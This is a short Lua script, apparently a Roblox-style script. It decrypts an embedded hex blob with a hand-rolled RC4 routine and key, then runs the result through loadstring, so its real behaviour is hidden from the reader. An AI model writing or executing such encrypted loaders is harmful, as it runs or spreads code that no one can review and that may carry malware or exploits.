--[[ ⚓ El Capitan on top ]]
local k="ae4b80c9da680e1f679287299f596e9d29d003990b3fa3ce3cee61b679df357a"
local d="895f3c94f407c261900106b551ed360235b88ce484cd76e6fe280b681f6368cc98dac26f43710e292ed5da70a814544ab20c14e1db8b1ee71ac05bf49aa9e041b8419f97c872a73a0aa3e777197321af025d9e641282fd5c55886b048327e9ff9b796db152aa589ac3e419f3fcb1a2e4ba13800da92046a783ec60fbe61955a30049844264c77e789f70cbcccb57e27cbba358412088bafad36d25f149b3a05b58a71656ec194b8946fddcce9a0fb1b7b520ce7c76d65422800d8174dbd453e3526eb0b22f02763a1c528aa916de78a50e0d1299e0a3ff5afd72d2be230eef74386ad3ccb905912b4e290e45062443cc4e0e92ca1ebd0db5deb1864d489f1f8ef66fdfe59c9bc01da0a9764dd1ef1fc61df26c6b70520de167ebed61e889aa3541c05a12e8cabe0e92da77caedb3ef9a2617c954bff9a45ea154085567268d7d84a38d6766172138ad1c5a184aabb0252578c10291ea96bd37926030c291abc8aa83feba21831b8a204005d0d2a03bfa93f954d7c19a36477335e947a58ea22c8285acd635ab9a19431e08325fca8d369e876ce05ec25228482aa4a4177ca8683d1f334a03d51905251a0936e704fbfb9aa44a68e3d20be2b79bab65dd6210339f28970735a84cf350140d82180b040f039ff8bc29d8417581a16c3ab3f2aa77381097"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
